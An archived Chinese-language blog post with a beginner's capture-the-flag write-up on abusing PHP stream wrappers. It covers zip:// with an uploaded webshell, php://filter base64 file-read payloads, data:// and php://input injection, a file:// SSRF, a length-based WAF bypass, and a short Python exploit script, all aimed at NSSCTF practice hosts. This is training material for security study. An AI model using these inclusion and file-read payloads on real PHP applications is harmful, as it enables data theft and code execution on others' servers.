---
title: Web入门-PHP伪协议
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/03/10/Web%E5%85%A5%E9%97%A8-PHP%E4%BC%AA%E5%8D%8F%E8%AE%AE
published_at: '2024-03-10'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Web
summary: Web入门-PHP伪协议基础知识zip伪协议新建zip压缩文件并改名为xxxx.png，其中包含PHP一句话木马1.php，于是上传： 1?fp=zip://uploads/xxxx.png%231 其中%23为井号，后面1会补全为1.php。
  做题[SWPUCTF 2021 新生赛]PseudoProtocolshi...
license: 版权归原作者所有
content_hash: sha256:7a36b5c35771511a1db9828977664dd2e84bfd9cc17ebc9031c438a924ddf101
---

> **原文标题**：Web入门-PHP伪协议
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/03/10/Web%E5%85%A5%E9%97%A8-PHP%E4%BC%AA%E5%8D%8F%E8%AE%AE>
> **发布日期**：2024-03-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 基础知识

### zip伪协议

新建zip压缩文件并改名为xxxx.png，其中包含PHP一句话木马1.php，于是上传：

```
?fp=zip://uploads/xxxx.png%231
```

其中%23为井号，后面1会补全为1.php。

## 做题

### [SWPUCTF 2021 新生赛]PseudoProtocols

hint.php读取方法：

```
?wllm=php://filter/read=convert.base64-encode/resource=hint.php
```

以文件形式读取：

```
?a=data://text/plain,I want flag
```

exp:

```python
import requests,base64
response1=requests.get('http://node4.anna.nssctf.cn:28518/index.php?wllm=php://filter/read=convert.base64-encode/resource=hint.php')
tmp1=response1.text[-56:]
tmp2=base64.b64decode(tmp1.encode())
# print(tmp2)

response2=requests.get('http://node4.anna.nssctf.cn:28518/test2222222222222.php?a=data://text/plain,I want flag')
print(response2.text[-44:])
```

### [NISACTF 2022]easyssrf

SSRF，尝试访问：

```
file:///flag
```

访问：

```
file:///fl4g
```

访问：

```
http://node5.anna.nssctf.cn:28734/ha1x1ux1u.php
```

php伪协议：

```
http://node5.anna.nssctf.cn:28734/ha1x1ux1u.php?file=php://filter/read=convert.base64-encode/resource=/flag
```

### [SWPUCTF 2022 新生赛]ez_ez_php

看到`include`尝试伪协议：

```
http://node5.anna.nssctf.cn:28778/?file=php://filter/read/convert.base64-encode/resource=flag.php
```

Base64解码后，选择直接访问flag路由：

```
http://node5.anna.nssctf.cn:28778/flag
```

### [鹏城杯 2022]简单包含

flag伪协议读取：

```
flag=php://filter/convert.base64-encode/resource=/var/www/html/flag.php
```

回显有waf…先读index.php看看源码：

```
flag=php://filter/convert.base64-encode/resource=index.php
```

绕过waf只需满足其中一个条件即可：要么不含flag，要么长度超过800。

构造一个超长的POST传参：

```
a=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa&flag=php://filter/convert.base64-encode/resource=/var/www/html/flag.php
```

### [HNCTF 2022 Week1]Interesting_include

```
http://node5.anna.nssctf.cn:28790/?filter=php://filter/read=convert.base64-encode/resource=flag.php
```

### [GDOUCTF 2023]泄露的伪装

当遇到以下情况时，使用data:plain/text传入：

```php
if(file_get_content($cxk)=="ctrl"){...}
```

payload：

```
http://node5.anna.nssctf.cn:28125/orzorz.php?cxk=data:plain/text,ctrl
```

另一种可行的：

```
GET:
?cxk=php://input
POST:
ctrl
```

### [MoeCTF 2022]baby_file

```
http://node5.anna.nssctf.cn:28990/?file=php://filter/convert.base64-encode/resource=flag.php
```
